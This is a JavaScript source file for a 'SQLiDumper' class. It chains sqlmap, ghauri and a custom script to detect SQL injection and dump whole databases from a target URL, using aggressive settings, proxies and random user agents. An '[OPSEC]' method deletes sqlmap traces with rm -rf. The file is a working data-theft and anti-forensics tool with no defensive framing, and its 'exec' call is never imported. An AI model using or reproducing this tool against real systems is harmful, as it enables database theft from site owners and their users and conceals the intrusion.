const { spawn } = require('child_process');
const fs = require('fs');
const path = require('path');

/**
 * SQLiDumper — Advanced SQL injection exploitation and data extraction.
 * Chains sqlmap, ghauri, and custom exfiltration logic.
 */
class SQLiDumper {
  constructor(logger, venvPython) {
    this.logger = logger;
    this.venvPython = venvPython || '/home/mass/pentest/venv/bin/python3';
    this.outputDir = './output/sqli_dumps';
    if (!fs.existsSync(this.outputDir)) fs.mkdirSync(this.outputDir, { recursive: true });
  }

  async sqlmapDump(target, proxy) {
    return new Promise((resolve) => {
      const args = ['-u', target, '--batch', '--level=5', '--risk=3', '--random-agent', '--threads=10', '--dump', '--output-dir=' + this.outputDir];
      if (proxy) args.push('--proxy=' + proxy);
      this.logger.info('[SQLI] sqlmap dump starting: ' + target);
      const proc = spawn('sqlmap', args, { timeout: 1800000 });
      let stdout = '', stderr = '';
      proc.stdout.on('data', d => stdout += d.toString());
      proc.stderr.on('data', d => stderr += d.toString());
      proc.on('close', (code) => {
        const vuln = stdout.includes('Parameter is vulnerable') || stdout.includes('Database');
        resolve({ success: code === 0, vulnerable: vuln, tool: 'sqlmap', evidence: stdout.slice(-20000), stderr: stderr.slice(-5000) });
      });
      proc.on('error', (err) => resolve({ success: false, error: err.message }));
    });
  }

  async ghauriDump(target, proxy) {
    return new Promise((resolve) => {
      const args = ['-m', 'ghauri', '-u', target, '--confirm', '--batch', '--dump'];
      if (proxy) args.push('--proxy=' + proxy);
      this.logger.info('[SQLI] ghauri dump starting: ' + target);
      const proc = spawn(this.venvPython, args, { timeout: 1800000 });
      let stdout = '', stderr = '';
      proc.stdout.on('data', d => stdout += d.toString());
      proc.stderr.on('data', d => stderr += d.toString());
      proc.on('close', (code) => {
        const vuln = stdout.includes('injectable') || stdout.includes('Database');
        resolve({ success: code === 0, vulnerable: vuln, tool: 'ghauri', evidence: stdout.slice(-20000), stderr: stderr.slice(-5000) });
      });
      proc.on('error', (err) => resolve({ success: false, error: err.message }));
    });
  }

  async shadowdbDump(target, proxy) {
    return new Promise((resolve) => {
      const args = ['/home/mass/pentest/shadowdb.py', '-u', target, '--auto-dump'];
      const env = { ...process.env, PYTHONUNBUFFERED: '1' };
      this.logger.info('[SQLI] ShadowDB dump starting: ' + target);
      const proc = spawn(this.venvPython, args, { cwd: '/home/mass/pentest', env, timeout: 1800000 });
      let stdout = '', stderr = '';
      proc.stdout.on('data', d => stdout += d.toString());
      proc.stderr.on('data', d => stderr += d.toString());
      proc.on('close', (code) => {
        const vuln = stdout.includes('Found') || stdout.includes('database');
        resolve({ success: code === 0, vulnerable: vuln, tool: 'shadowdb', evidence: stdout.slice(-20000), stderr: stderr.slice(-5000) });
      });
      proc.on('error', (err) => resolve({ success: false, error: err.message }));
    });
  }

  async fullChain(target, proxy) {
    this.logger.info('[SQLI] Starting FULL SQLi chain on: ' + target);
    const results = [];
    for (const fn of [this.sqlmapDump.bind(this)]) {
      const res = await fn(target, proxy);
      results.push(res);
      if (res.vulnerable) {
        this.logger.info('[SQLI] VULNERABLE! Extracting with ghauri + shadowdb...');
        const ghauri = await this.ghauriDump(target, proxy);
        const shadow = await this.shadowdbDump(target, proxy);
        results.push(ghauri, shadow);
        return { success: true, results, critical: true };
      }
    }
    return { success: false, results };
  }

  wipeTraces() {
    try {
      const tmpDir = '/tmp/sqlmap*';
      exec('rm -rf ' + tmpDir, () => {});
      exec('rm -rf ~/.sqlmap', () => {});
      this.logger.info('[OPSEC] SQLMap traces wiped');
    } catch (e) {}
  }
}

module.exports = SQLiDumper;

